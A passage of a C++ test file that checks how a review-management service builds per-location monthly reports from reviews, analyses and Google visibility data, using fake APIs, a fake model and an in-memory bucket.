// A location's reports end to end (FR-8, D-085, D-102, D-104), through the router and the jobs
// as the engine assembles them, with a fake Performance API, a scripted
// model, a bucket held in memory and a channel that keeps what it is given.
// Nothing leaves the test: no Google, no model, no bucket, no email.
//
// A report's page is one object in the public bucket under a random name,
// named on the row by the build right before its upload; the engine serves
// no report's page to anyone, signed in or not.

#include "api_fixture.hpp"
#include "db/repo_reports.hpp"
#include "db/sql.hpp"
#include "jobs/notifications.hpp"
#include "jobs/reports.hpp"

#include <gmock/gmock.h>

#include <functional>
#include <regex>

using namespace poni;
using namespace std::chrono_literals;
using test::FakeLlm;
using testing::HasSubstr;
using testing::Not;

namespace {

constexpr std::string_view kPublicBase = "https://storage.test/public/";

class Reports : public test::ApiTest {
protected:
    void SetUp() override {
        ApiTest::SetUp();
        add_spa_and_buffet();
        gbp_.add_location("9003", "LU DREAM SPA - Upper East Side");
        discover();
        spa_client_ = make_client("LU DREAM SPA");
        buffet_client_ = make_client("Gangnam AYCE Buffet");
        chelsea_ = link("9001", spa_client_);
        uptown_ = link("9003", spa_client_);
        buffet_ = link("9002", buffet_client_);
        become_test_clients();  // each location has America/New_York, read from Google Places at discovery

        start();
        notifier_.emplace(db(), clock_, jobs::NotifierOptions{.public_url = "http://localhost:5173"});
        notifier_->add_channel(channel_);
        jobs::install(registry_, *notifier_);
    }

    void TearDown() override {
        notifier_.reset();
        reporter_.reset();
        ApiTest::TearDown();
    }

    // (Re)starts the report service and the API, with or without the public bucket.
    void start(bool with_bucket = true) {
        reporter_.emplace(db(), clock_, performance_, llm_, channel_, with_bucket ? &public_ : nullptr);
        api_reporter_ = &*reporter_;
        api_options_.llm_providers = {"anthropic", "dashscope"};
        build({});
        browser_ = sign_in();
        if (!jobs_registered_) {
            jobs_registered_ = true;
            // The handlers ask reporter_ each time, so a restarted service is the one they use.
            registry_.add(std::string(repo::kBuildReportKind), [this](const jobs::Job& job) -> boost::asio::awaitable<void> {
                co_await reporter_->build(job.payload.at("report_id").to_number<std::int64_t>(), job.attempts >= job.max_attempts);
            });
        }
    }



    // A review in the mirror, written at `created` (RFC 3339). Returns its id.
    std::int64_t add_review(std::int64_t location, const std::string& gid, int stars, const std::string& created, const std::string& text = "",
                            std::optional<std::string> replied_at = std::nullopt, const std::string& name = "A Reviewer",
                            std::optional<std::string> photo = std::nullopt) {
        pqxx::work tx{conn()};
        const auto id = tx.query_value<std::int64_t>(
            "INSERT INTO reviews (location_id, google_review_id, google_resource_name, rating, comment, original_text, reviewer_name, "
            "reviewer_photo_url, google_created_at, google_updated_at, reply_text, google_reply_updated_at, reply_origin, raw, first_seen_at, "
            "last_seen_at, last_changed_at) VALUES ($1, $2, 'accounts/111/locations/x/reviews/' || $2, $3, nullif($4, ''), "
            "nullif($4, ''), $5, $6, $7::timestamptz, $7::timestamptz, CASE WHEN $8::text IS NULL THEN NULL ELSE 'Thank you!' END, "
            "$8::timestamptz, CASE WHEN $8::text IS NULL THEN NULL ELSE 'external' END, '{}', now(), now(), now()) RETURNING id",
            pqxx::params{location, gid, stars, text, name, photo, created, replied_at});
        tx.commit();
        return id;
    }

    // The review's analysis, as the pipeline would have stored it.
    void analyze(std::int64_t review, const std::string& sentiment, const std::string& topics = "[]", const std::string& items = "[]") {
        pqxx::work tx{conn()};
        tx.exec("INSERT INTO review_analyses (review_id, review_updated_at, status, language, script, sentiment, contains_complaint, "
                "topics, items, manipulation_suspected, industry_key, prompt_version, created_at) "
                "VALUES ($1, now(), 'ok', 'en', 'Latn', $2, false, $3::jsonb, $4::jsonb, false, 'wellness', 'test', now())",
                pqxx::params{review, sentiment, topics, items});
        tx.commit();
    }

    // "Generate now" for October 2026 (or another period), with its job run. Returns the report's id.
    std::int64_t generate(std::int64_t location, const std::string& from = "2026-10-01", const std::string& to = "2026-10-31") {
        const auto response = post(std::format("/api/locations/{}/reports", location),
                                   std::format(R"({{"period_start": "{}", "period_end": "{}"}})", from, to));
        EXPECT_EQ(response.status, 201u) << response.body;
        if (response.status != 201) return 0;
        const auto id = json(response).at("id").as_int64();
        run_jobs();
        return id;
    }

    boost::json::value report(std::int64_t id) { return read(std::format("/api/reports/{}", id)); }
    std::string status(std::int64_t id) { return std::string(report(id).at("status").as_string()); }
    boost::json::value data(std::int64_t id) {
        return boost::json::parse(value<std::string>(std::format("SELECT data::text FROM reports WHERE id = {}", id)));
    }
    // The name of the report's page, as the row holds it ("" while it has none).
    std::string page_object(std::int64_t id) {
        return value<std::string>(std::format("SELECT coalesce(page_object, '') FROM reports WHERE id = {}", id));
    }
    // The page, as the build put it into the bucket.
    std::string html(std::int64_t id) { return public_.objects.at(page_object(id)).body; }
    // The name of the report's archive, as the row holds it ("" while it has none).
    std::string archive_object(std::int64_t id) {
        return value<std::string>(std::format("SELECT coalesce(archive_object, '') FROM reports WHERE id = {}", id));
    }
    http::Response discard(std::int64_t id) { return post(std::format("/api/reports/{}/discard", id)); }
    // A report built from one review, ready, its page in the bucket.
    std::int64_t ready_report() {
        add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
        return generate(chelsea_);
    }
    // The report's discard entries in the audit log.
    std::int64_t discard_entries(std::int64_t id) {
        return count(std::format("audit_log WHERE action = 'report.discard' AND object_id = '{}'", id));
    }
    // A report whose page was copied to its archive and then deleted, as one discard leaves it, and the call's answer.
    void expect_moved_to_the_archive(std::int64_t id, const std::string& page, const storage::Object& original, const http::Response& response) {
        ASSERT_EQ(response.status, 200u) << response.body;
        const auto answer = json(response);
        const auto archive = archive_object(id);
        EXPECT_TRUE(std::regex_match(archive, std::regex(R"(a/[A-Za-z0-9_-]{43}\.html)"))) << archive;
        EXPECT_NE(archive.substr(2), page.substr(2)) << "a new token, not the page's";
        EXPECT_EQ(answer.at("status").as_string(), "discarded");
        EXPECT_TRUE(answer.at("url").is_null());
        EXPECT_EQ(answer.at("archive_url").as_string(), std::string(kPublicBase) + archive);
        EXPECT_EQ(public_.operations, (std::vector<std::string>{"copy " + page + " " + archive, "remove " + page}));
        EXPECT_FALSE(public_.objects.contains(page));
        ASSERT_TRUE(public_.objects.contains(archive));
        const auto& kept = public_.objects.at(archive);
        EXPECT_EQ(kept.body, original.body);
        EXPECT_EQ(kept.content_type, original.content_type);
        EXPECT_EQ(kept.cache_control, original.cache_control);
    }
    // The status the report's discard entry records, before or after.
    std::string audited_status(std::int64_t id, std::string_view side) {
        return value<std::string>(std::format("SELECT {}->>'status' FROM audit_log WHERE action = 'report.discard' AND object_id = '{}'", side, id));
    }

    // Addresses a person's send of the location's reports can go to (D-111): a schedule of the location that is
    // switched off, so that it runs nothing, with these recipients. Returns its id.
    std::int64_t recipients(std::int64_t location, const std::string& list) {
        return schedule(location, std::format(R"("enabled": false, "recipients": {})", list));
    }
    // What a person does on the settings page; in this test's throwaway database.
    void sending_on() { exec("UPDATE system_settings SET email_sending_enabled = true"); }
    // A sending mailbox as connecting it stores one, with its address (D-100); in this test's throwaway database.
    // Nothing reads the token here: the channel is a fake.
    void connect_mailbox() {
        exec(std::format("INSERT INTO credentials (name, ciphertext, key_id, account_email, created_at, updated_at) "
                         "VALUES ('{}', 'sealed', 'key', 'reports@poni.example', now(), now())",
                         repo::kGmailCredential));
    }

    // A whole schedule's input (D-111): a new daily one at 09:00, on, to one recipient, with the location's
    // sections, and `rest` ("member": value, ...) laid over it.
    static boost::json::object schedule_object(const std::string& rest) {
        auto body = boost::json::parse(R"({"id": null, "frequency": "daily", "weekday": null, "month_day": null, "time": "09:00", "enabled": true,
                                           "auto_send": false, "recipients": ["owner@spa.example"], "sections": null})")
                        .as_object();
        if (!rest.empty()) {
            for (const auto& [key, value] : boost::json::parse("{" + rest + "}").as_object()) body[key] = value;
        }
        return body;
    }
    // A person's save of the location's schedules on its report settings page: the settings as read, `change` made to
    // their list of schedules, and the whole sent with the ETag that was read.
    http::Response save_schedules(std::int64_t location, const std::function<void(boost::json::array&)>& change) {
        const auto path = report_settings_path(location);
        const auto current = get(path, browser_);
        EXPECT_EQ(current.status, 200u) << current.body;
        auto body = report_settings_input(json(current).as_object());
        change(body.at("schedules").as_array());
        return put(path, boost::json::serialize(body), if_match(header(current, "ETag")));
    }
    // A new schedule, saved beside the location's others.
    http::Response add_schedule(std::int64_t location, const std::string& rest) {
        return save_schedules(location, [&](boost::json::array& schedules) { schedules.push_back(schedule_object(rest)); });
    }
    // The same, which must be accepted; returns the new schedule's id.
    std::int64_t schedule(std::int64_t location, const std::string& rest) {
        const auto response = add_schedule(location, rest);
        EXPECT_EQ(response.status, 200u) << response.body;
        if (response.status != 200) return 0;
        return json(response).at("schedules").as_array().back().at("id").as_int64();  // oldest first: the new one is last
    }
    // One schedule of report settings as served; null if they have none with that id.
    static boost::json::value schedule_in(const boost::json::value& settings, std::int64_t id) {
        for (const auto& item : settings.at("schedules").as_array()) {
            if (item.at("id").as_int64() == id) return item;
        }
        return nullptr;
    }
    // A schedule as the dashboard reads it, from the location's report settings; null once it is gone.
    boost::json::value listed_schedule(std::int64_t location, std::int64_t id) { return schedule_in(read(report_settings_path(location)), id); }
    std::size_t schedule_count(std::int64_t location) { return read(report_settings_path(location)).at("schedules").as_array().size(); }
    // A person's change of one schedule: `rest` laid over it as read, and the settings saved whole.
    http::Response change_schedule(std::int64_t location, std::int64_t id, const std::string& rest) {
        return save_schedules(location, [&](boost::json::array& schedules) {
            for (auto& item : schedules) {
                if (item.at("id").as_int64() != id) continue;
                for (const auto& [key, value] : boost::json::parse("{" + rest + "}").as_object()) item.as_object()[key] = value;
            }
        });
    }
    // A person's removal of one schedule: the settings saved without it.
    http::Response remove_schedule(std::int64_t location, std::int64_t id) {
        return save_schedules(location, [&](boost::json::array& schedules) {
            const auto gone = std::ranges::find_if(schedules, [&](const boost::json::value& item) { return item.at("id").as_int64() == id; });
            if (gone != schedules.end()) schedules.erase(gone);
        });
    }

    FakeLlm llm_;
    test::FakePerformance performance_;
    test::FakeStore public_{std::string(kPublicBase)};
    test::FakeChannel channel_;
    std::optional<jobs::Reporter> reporter_;
    std::optional<jobs::Notifier> notifier_;
    bool jobs_registered_ = false;
    std::int64_t chelsea_ = 0, uptown_ = 0;
};

}  // namespace

// ---- building ------------------------------------------------------------------------

TEST_F(Reports, AReportCountsTheReviewsOfItsLocationAndPeriodInTheLocationsTimeZone) {
    // October 2026 in New York. The edges: 03:30 UTC is 23:30 the evening before.
    const auto praised = add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely head spa", "2026-10-05T17:00:00Z");
    add_review(chelsea_, "a2", 4, "2026-10-06T15:00:00Z", "Good");
    const auto complaint = add_review(chelsea_, "b1", 1, "2026-10-07T15:00:00Z", "The room was cold and nobody cared");
    add_review(chelsea_, "edge-in", 5, "2026-11-01T03:30:00Z", "Still October here");
    add_review(chelsea_, "edge-out", 2, "2026-10-01T03:30:00Z", "Still September here");
    add_review(chelsea_, "sep", 3, "2026-09-15T15:00:00Z", "September");
    add_review(chelsea_, "nov", 1, "2026-11-05T15:00:00Z", "November");
    // The client's other location is not this location's report (D-102).
    add_review(uptown_, "other-location", 1, "2026-10-10T15:00:00Z", "Another location's review");
    const auto elsewhere = add_review(uptown_, "other-case", 1, "2026-10-11T15:00:00Z", "Cold at the other one");
    exec(std::format("INSERT INTO escalations (review_id, opened_at, updated_at) "
                     "VALUES ({}, '2026-10-11T16:00:00Z', '2026-10-11T16:00:00Z')",
                     elsewhere));
    const auto removed = add_review(chelsea_, "gone", 1, "2026-10-08T15:00:00Z", "Removed by Google");
    exec(std::format("UPDATE reviews SET removed_at = now() WHERE id = {}", removed));
    analyze(praised, "positive", R"([{"id": "treatment_quality", "polarity": "positive"}])",
            R"([{"name": "Head spa", "type": "treatment", "polarity": "positive"}])");
    analyze(complaint, "negative", R"([{"id": "ambience", "polarity": "negative"}])");
    exec(std::format("INSERT INTO escalations (review_id, opened_at, updated_at) "
                     "VALUES ({}, '2026-10-07T16:00:00Z', '2026-10-07T16:00:00Z')",
                     complaint));

    const auto id = generate(chelsea_);
    EXPECT_EQ(status(id), "ready");
    const auto d = data(id);
    EXPECT_EQ(d.at("location_id").as_int64(), chelsea_);
    EXPECT_EQ(d.at("location_title").as_string(), "LU DREAM SPA - Chelsea");
    EXPECT_EQ(d.at("time_zone").as_string(), "America/New_York");
    EXPECT_EQ(d.at("previous_start").as_string(), "2026-09-01");
    const auto& now = d.at("reviews");
    EXPECT_EQ(now.at("new_reviews").as_int64(), 4);
    EXPECT_DOUBLE_EQ(now.at("average_rating").to_number<double>(), 3.75);
    EXPECT_EQ(boost::json::serialize(now.at("stars")), "[1,0,0,1,2]");
    EXPECT_EQ(now.at("replied").as_int64(), 1);
    EXPECT_DOUBLE_EQ(now.at("response_rate").to_number<double>(), 0.25);
    EXPECT_DOUBLE_EQ(now.at("median_response_hours").to_number<double>(), 2.0);
    EXPECT_EQ(now.at("positive").as_int64(), 1);
    EXPECT_EQ(now.at("negative").as_int64(), 1);
    EXPECT_EQ(d.at("previous").at("new_reviews").as_int64(), 2);  // the September one and the edge
    EXPECT_DOUBLE_EQ(d.at("previous").at("average_rating").to_number<double>(), 2.5);
    // The overall rating: every review of the location up to the end of October that was not removed.
    EXPECT_EQ(d.at("running_count").as_int64(), 6);
    EXPECT_EQ(d.at("topics_praised").at(0).at("label").as_string(), "Treatment quality and technique");
    EXPECT_EQ(d.at("items_praised").at(0).at("label").as_string(), "Head spa");
    EXPECT_EQ(d.at("topics_complained").at(0).at("count").as_int64(), 1);
    EXPECT_EQ(d.at("escalations_opened").as_int64(), 1);
    EXPECT_EQ(d.at("escalations_closed").as_int64(), 0);
    EXPECT_EQ(d.at("highlights_worst").at(0).at("text").as_string(), "The room was cold and nobody cared");

    const auto page = html(id);
    EXPECT_THAT(page, HasSubstr("October 1 to 31, 2026"));
    EXPECT_THAT(page, HasSubstr("Lovely head spa"));
    EXPECT_THAT(page, HasSubstr("A Reviewer"));
    EXPECT_THAT(page, HasSubstr("<h1>LU DREAM SPA - Chelsea</h1>"));
    EXPECT_THAT(page, Not(HasSubstr("Another location&#39;s review")));
    EXPECT_THAT(page, Not(HasSubstr("Removed by Google")));

    // The API's view of it, and the audit entry in the person's name.
    const auto listed = read(std::format("/api/reports?location_id={}", chelsea_));
    ASSERT_EQ(listed.at("total").as_int64(), 1);
    EXPECT_EQ(read(std::format("/api/reports?location_id={}", uptown_)).at("total").as_int64(), 0);
    EXPECT_EQ(listed.at("items").at(0).at("location_id").as_int64(), chelsea_);
    EXPECT_EQ(listed.at("items").at(0).at("location_title").as_string(), "LU DREAM SPA - Chelsea");
    EXPECT_EQ(listed.at("items").at(0).at("new_reviews").as_int64(), 4);
    // The two headline figures are the ones the built report holds, read from its data, in the list and when one is read.
    EXPECT_DOUBLE_EQ(listed.at("items").at(0).at("average_rating").to_number<double>(), 3.75);
    EXPECT_DOUBLE_EQ(listed.at("items").at(0).at("response_rate").to_number<double>(), 0.25);
    EXPECT_DOUBLE_EQ(report(id).at("average_rating").to_number<double>(), 3.75);
    EXPECT_DOUBLE_EQ(report(id).at("response_rate").to_number<double>(), 0.25);
    EXPECT_EQ(listed.at("items").at(0).at("requested_by").as_string(), "staff@heyponi.com");
    EXPECT_EQ(count("audit_log WHERE action = 'report.create' AND actor = 'staff@heyponi.com'"), 1);
}

// Which item types are people is read from the seeded profile (D-085 point 12): the
// wellness profile's "therapist" is one, its "treatment" is not.
TEST_F(Reports, TheListIsOrderedByCreatedAtEitherWayAndPagesTheSameWayBack) {
    const auto oldest = generate(chelsea_, "2026-07-01", "2026-07-31");
    const auto tie_low = generate(chelsea_, "2026-08-01", "2026-08-31");
    const auto tie_high = generate(uptown_, "2026-08-01", "2026-08-31");
    const auto newest = generate(chelsea_, "2026-09-01", "2026-09-30");
    // Asked for out of id order, and two at the same moment: the id decides between those, in both directions.
    exec(std::format("UPDATE reports SET created_at = '2026-11-03T00:00:00Z' WHERE id = {}", oldest));
    exec(std::format("UPDATE reports SET created_at = '2026-11-04T00:00:00Z' WHERE id IN ({}, {})", tie_low, tie_high));
    exec(std::format("UPDATE reports SET created_at = '2026-11-05T00:00:00Z' WHERE id = {}", newest));
    const auto ids = [&](const std::string& query) {
        std::vector<std::int64_t> out;
        for (const auto& item : read("/api/reports" + query).at("items").as_array()) out.push_back(item.at("id").as_int64());
        return out;
    };

    const std::vector<std::int64_t> newest_first{newest, tie_high, tie_low, oldest};
    const std::vector<std::int64_t> oldest_first(newest_first.rbegin(), newest_first.rend());
    EXPECT_EQ(ids(""), newest_first) << "without `sort` and `order`, newest first";
    EXPECT_EQ(ids("?sort=created_at&order=desc"), newest_first);
    EXPECT_EQ(ids("?order=asc"), oldest_first);
    EXPECT_EQ(ids("?sort=created_at&order=asc"), oldest_first);

    // The tie sits across the page boundary: each page holds one of the two, in both directions.
    for (const auto& [order, expected] : {std::pair{"asc", oldest_first}, std::pair{"desc", newest_first}}) {
        std::vector<std::int64_t> paged;
        for (const auto* page : {"1", "2"}) {
            const auto items = ids(std::format("?order={}&per_page=2&page={}", order, page));
            paged.insert(paged.end(), items.begin(), items.end());
        }
        EXPECT_EQ(paged, expected) << order;
    }
    EXPECT_EQ(ids(std::format("?order=asc&location_id={}&per_page=2", chelsea_)), (std::vector<std::int64_t>{oldest, tie_low}))
        << "with a filter and paging";

    for (const auto* bad : {"?sort=period_start", "?sort=id", "?order=up", "?order=ASC"}) {
        EXPECT_EQ(get(std::string("/api/reports") + bad, browser_).status, 400u) << bad;
    }
}

TEST_F(Reports, NamedStaffAreListedApartFromTheItems) {
    const auto a = add_review(chelsea_, "s1", 5, "2026-10-05T15:00:00Z", "Anna was wonderful");
    const auto b = add_review(chelsea_, "s2", 5, "2026-10-06T15:00:00Z", "anna and the head spa");
    const auto c = add_review(chelsea_, "s3", 2, "2026-10-07T15:00:00Z", "Bo was rough");
    add_review(chelsea_, "s4", 4, "2026-10-08T15:00:00Z", "Nice");
    // Someone at the client's other location is that location's.
    const auto elsewhere = add_review(uptown_, "s5", 5, "2026-10-09T15:00:00Z", "Cara was great");
    analyze(a, "positive", "[]", R"([{"name": "Anna", "type": "therapist", "polarity": "positive"}])");
    analyze(b, "positive", "[]",
            R"([{"name": "anna", "type": "therapist", "polarity": "positive"}, {"name": "Head spa", "type": "treatment", "polarity": "positive"}])");
    analyze(c, "negative", "[]", R"([{"name": "Bo", "type": "therapist", "polarity": "negative"}])");
    analyze(elsewhere, "positive", "[]", R"([{"name": "Cara", "type": "therapist", "polarity": "positive"}])");

    const auto id = generate(chelsea_);
    const auto d = data(id);
    EXPECT_EQ(d.at("version").as_int64(), 4);
    // The therapists are not items; the treatment is.
    ASSERT_EQ(d.at("items_praised").as_array().size(), 1u);
    EXPECT_EQ(d.at("items_praised").at(0).at("label").as_string(), "Head spa");
    EXPECT_TRUE(d.at("items_complained").as_array().empty());
    const auto& staff = d.at("staff");
    EXPECT_EQ(staff.at("reviews_naming").as_int64(), 3);
    // Anna and anna are one person, under the name as first written.
    ASSERT_EQ(staff.at("recognized").as_array().size(), 1u);
    EXPECT_EQ(staff.at("recognized").at(0).at("name").as_string(), "Anna");
    EXPECT_EQ(staff.at("recognized").at(0).at("positive").as_int64(), 2);
    EXPECT_EQ(staff.at("recognized").at(0).at("rank").as_int64(), 1);
    ASSERT_EQ(staff.at("complained").as_array().size(), 1u);
    EXPECT_EQ(staff.at("complained").at(0).at("name").as_string(), "Bo");
    EXPECT_EQ(staff.at("complained").at(0).at("negative").as_int64(), 1);

    const auto page = html(id);
    EXPECT_THAT(page, HasSubstr("<h2>Employee recognition</h2>"));
    EXPECT_THAT(page, Not(HasSubstr("Cara")));
    EXPECT_THAT(page, HasSubstr("Based on 3 reviews that named a staff member"));
}

// An industry whose profile has no person type gives no section; a report
// stored in an older shape is still read as it was (D-085).
TEST_F(Reports, AnIndustryWithoutPeopleHasNoSectionAndAnOldReportIsReadAsItWas) {
    reseed("UPDATE kb_industries SET item_types = (SELECT jsonb_agg(t - 'person') FROM jsonb_array_elements(item_types) t)");
    const auto r = add_review(chelsea_, "s1", 5, "2026-10-05T15:00:00Z", "Anna was wonderful");
    analyze(r, "positive", "[]", R"([{"name": "Anna", "type": "therapist", "polarity": "positive"}])");
    const auto id = generate(chelsea_);
    const auto d = data(id);
    EXPECT_FALSE(d.as_object().contains("staff") && !d.at("staff").is_null());
    EXPECT_EQ(d.at("items_praised").at(0).at("label").as_string(), "Anna");
    EXPECT_THAT(html(id), Not(HasSubstr("Employee recognition")));

    // What version 2 stored, before D-102: a list of locations, and a location on each highlight and staff row.
    ASSERT_EQ(d.at("highlights_best").as_array().size(), 1u);
    exec(std::format("UPDATE reports SET data = jsonb_set(data, '{{highlights_best,0,location_title}}', '\"LU DREAM SPA - Chelsea\"') || "
                     "'{{\"version\": 2, \"locations\": [], \"staff\": {{\"reviews_naming\": 1, \"recognized\": [{{\"rank\": 1, "
                     "\"location_id\": {}, \"location_title\": \"LU DREAM SPA - Chelsea\", \"name\": \"Anna\", \"positive\": 1, "
                     "\"negative\": 0}}], \"complained\": []}}}}' WHERE id = {}",
                     chelsea_, id));
    EXPECT_TRUE(data(id).at("highlights_best").at(0).as_object().contains("location_title"));
    const auto response = get(std::format("/api/reports/{}", id), browser_);
    ASSERT_EQ(response.status, 200u) << response.body;
    EXPECT_EQ(json(response).at("new_reviews").as_int64(), 1);
}

TEST_F(Reports, ALocationWithoutAnyReviewGetsAReportThatSaysSo) {
    const auto id = generate(buffet_);
    EXPECT_EQ(status(id), "ready");
    const auto d = data(id);
    EXPECT_EQ(d.at("reviews").at("new_reviews").as_int64(), 0);
    EXPECT_TRUE(d.at("reviews").at("average_rating").is_null());
    // A period without reviews has a count and no figures: null, not zero.
    EXPECT_EQ(report(id).at("new_reviews").as_int64(), 0);
    EXPECT_TRUE(report(id).at("average_rating").is_null());
    EXPECT_TRUE(report(id).at("response_rate").is_null());
    EXPECT_TRUE(d.at("running_average").is_null());
    EXPECT_FALSE(d.at("visibility").at("available").as_bool());
    EXPECT_THAT(html(id), HasSubstr("No new reviews in this period."));
    // Nothing to summarize, so the model was not asked.
    EXPECT_EQ(llm_.calls("summary"), 0u);
    EXPECT_TRUE(report(id).at("summary").is_null());
}

TEST_F(Reports, AReportStillBuildingHasNoFigures) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely head spa", "2026-10-05T17:00:00Z");
    const auto response = post(std::format("/api/locations/{}/reports", chelsea_), R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})");
    ASSERT_EQ(response.status, 201u) << response.body;
    const auto made = json(response);
    EXPECT_EQ(made.at("status").as_string(), "building");
    for (const auto* member : {"new_reviews", "average_rating", "response_rate", "summary"}) {
        EXPECT_TRUE(made.at(member).is_null()) << member;
    }
    run_jobs();
    EXPECT_EQ(report(made.at("id").as_int64()).at("new_reviews").as_int64(), 1);
    EXPECT_DOUBLE_EQ(report(made.at("id").as_int64()).at("average_rating").to_number<double>(), 5.0);
    EXPECT_DOUBLE_EQ(report(made.at("id").as_int64()).at("response_rate").to_number<double>(), 1.0);
}

TEST_F(Reports, VisibilityComesFromGoogleWhenTheReportIsBuilt) {
    using namespace std::chrono;
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    for (unsigned d = 1; d <= 31; ++d) {
        performance_.set("9001", "BUSINESS_IMPRESSIONS_MOBILE_MAPS", 2026y / October / d, 100);
        performance_.set("9001", "BUSINESS_IMPRESSIONS_MOBILE_SEARCH", 2026y / October / d, 10);
    }
    for (unsigned d = 1; d <= 30; ++d) performance_.set("9001", "BUSINESS_IMPRESSIONS_MOBILE_MAPS", 2026y / September / d, 50);
    performance_.set("9001", "CALL_CLICKS", 2026y / October / 12, 9);
    performance_.keywords["9001"]["2026-10"] = {{"head spa nyc", 400, {}}, {"spa near me", {}, 15}};
    // The numbers of the client's other location are not this report's.
    performance_.set("9003", "CALL_CLICKS", 2026y / October / 12, 1000);
    performance_.keywords["9003"]["2026-10"] = {{"head spa nyc", 100, {}}};

    const auto id = generate(chelsea_);
    const auto v = data(id).at("visibility");
    EXPECT_TRUE(v.at("available").as_bool());
    EXPECT_TRUE(v.at("complete").as_bool());
    EXPECT_EQ(v.at("as_of").as_string(), "2026-10-31");
    EXPECT_EQ(v.at("totals").at("maps_mobile").as_int64(), 3100);
    EXPECT_EQ(v.at("totals").at("search_mobile").as_int64(), 310);
    EXPECT_EQ(v.at("totals").at("calls").as_int64(), 9);
    EXPECT_EQ(v.at("previous").at("maps_mobile").as_int64(), 1500);
    EXPECT_EQ(data(id).at("keywords").at("month").as_string(), "2026-10");
    EXPECT_EQ(data(id).at("keywords").at("items").at(0).at("impressions").as_int64(), 400);
    EXPECT_EQ(performance_.daily_calls, 1);  // one read of the location, covering both periods
    EXPECT_THAT(html(id), HasSubstr("head spa nyc"));
    EXPECT_THAT(html(id), HasSubstr("fewer than 15"));
}

TEST_F(Reports, GooglesLagIsShownAsTheDayTheNumbersGoUpTo) {
    using namespace std::chrono;
    // A weekly report made on Monday November 9 for November 2 to 8; Google has data up to the 5th.
    for (unsigned d = 26; d <= 31; ++d) {
        performance_.set("9002", "WEBSITE_CLICKS", 2026y / October / d, 7);
        performance_.set("9002", "BUSINESS_IMPRESSIONS_MOBILE_SEARCH", 2026y / October / d, 100);
    }
    for (unsigned d = 1; d <= 5; ++d) {
        performance_.set("9002", "WEBSITE_CLICKS", 2026y / November / d, 7);
        performance_.set("9002", "BUSINESS_IMPRESSIONS_MOBILE_SEARCH", 2026y / November / d, 100);
    }
    // No keywords for November yet: October's are shown, and say so.
    performance_.keywords["9002"]["2026-10"] = {{"buffet near me", 3000, {}}};

    const auto id = generate(buffet_, "2026-11-02", "2026-11-08");
    const auto d = data(id);
    EXPECT_EQ(d.at("visibility").at("as_of").as_string(), "2026-11-05");
    EXPECT_FALSE(d.at("visibility").at("complete").as_bool());
    EXPECT_EQ(d.at("visibility").at("totals").at("website_clicks").as_int64(), 28);
    EXPECT_TRUE(d.at("visibility").at("previous").is_null());
    EXPECT_EQ(d.at("keywords").at("month").as_string(), "2026-10");
    EXPECT_THAT(html(id), HasSubstr("they go up to November 5, 2026"));
    EXPECT_THAT(html(id), HasSubstr("What people searched for, October 2026"));
}

TEST_F(Reports, AnOutageAtGoogleIsRetriedAndThenTheReportIsBuiltWithoutVisibility) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    for (int i = 0; i < repo::kBuildReportAttempts; ++i) {
        performance_.failures.push_back({google::ApiError::Kind::unavailable, 503, "backend error"});
    }
    const auto id = generate(chelsea_);
    EXPECT_EQ(status(id), "building");
    for (int attempt = 1; attempt < repo::kBuildReportAttempts; ++attempt) {
        clock_.advance(2h);
        run_jobs();
    }
    EXPECT_EQ(status(id), "ready");
    const auto v = data(id).at("visibility");
    // The location's read failed for good.
    EXPECT_FALSE(v.at("available").as_bool());
    EXPECT_EQ(v.at("detail").as_string(), "backend error");
    // Google's error text stays off the page a client reads.
    EXPECT_THAT(html(id), Not(HasSubstr("backend error")));
    EXPECT_THAT(html(id), HasSubstr("Google could not be asked for the visibility numbers"));
    EXPECT_EQ(data(id).at("reviews").at("new_reviews").as_int64(), 1);
}

TEST_F(Reports, ANetworkFailureIsRetriedAndThenTheReportIsBuiltWithoutVisibility) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    performance_.daily_timeouts = repo::kBuildReportAttempts;
    const auto id = generate(chelsea_);
    EXPECT_EQ(status(id), "building");
    for (int attempt = 1; attempt < repo::kBuildReportAttempts; ++attempt) {
        clock_.advance(2h);
        run_jobs();
    }
    EXPECT_EQ(status(id), "ready");
    EXPECT_EQ(performance_.daily_calls, repo::kBuildReportAttempts);
    EXPECT_FALSE(data(id).at("visibility").at("available").as_bool());
    EXPECT_THAT(html(id), HasSubstr("Google could not be asked for the visibility numbers"));
}

// A report is built once: keywords that a network failure kept out are waited for, not left out for good.
TEST_F(Reports, ANetworkFailureWhileReadingSearchKeywordsIsRetried) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    performance_.keywords["9001"]["2026-10"] = {{"head spa nyc", 400, {}}};
    performance_.keyword_timeouts = 1;
    const auto id = generate(chelsea_);
    EXPECT_EQ(status(id), "building");
    clock_.advance(2h);
    run_jobs();
    EXPECT_EQ(status(id), "ready");
    EXPECT_EQ(data(id).at("keywords").at("month").as_string(), "2026-10");
    EXPECT_THAT(html(id), HasSubstr("head spa nyc"));
}

TEST_F(Reports, AnAccountThatIsNotConnectedDoesNotStopAReportAndIsNotRetried) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    performance_.failures.push_back({google::ApiError::Kind::not_configured, 0, "no GBP account is connected"});
    const auto id = generate(chelsea_);
    EXPECT_EQ(status(id), "ready");
    EXPECT_THAT(html(id), Not(HasSubstr("no GBP account is connected")));
    EXPECT_EQ(data(id).at("visibility").at("detail").as_string(), "no GBP account is connected");
    EXPECT_EQ(performance_.daily_calls, 1);
}

TEST_F(Reports, AJobThatKeepsFailingMarksTheReportFailed) {
    // A zone the system does not know any more: the job cannot work out the period.
    const auto response = post(std::format("/api/locations/{}/reports", chelsea_),
                               R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})");
    ASSERT_EQ(response.status, 201u);
    const auto id = json(response).at("id").as_int64();
    exec(std::format("UPDATE reports SET time_zone = 'Nowhere/Land' WHERE id = {}", id));
    for (int attempt = 0; attempt < repo::kBuildReportAttempts; ++attempt) {
        run_jobs();
        clock_.advance(2h);
    }
    const auto failed = report(id);
    EXPECT_EQ(failed.at("status").as_string(), "failed");
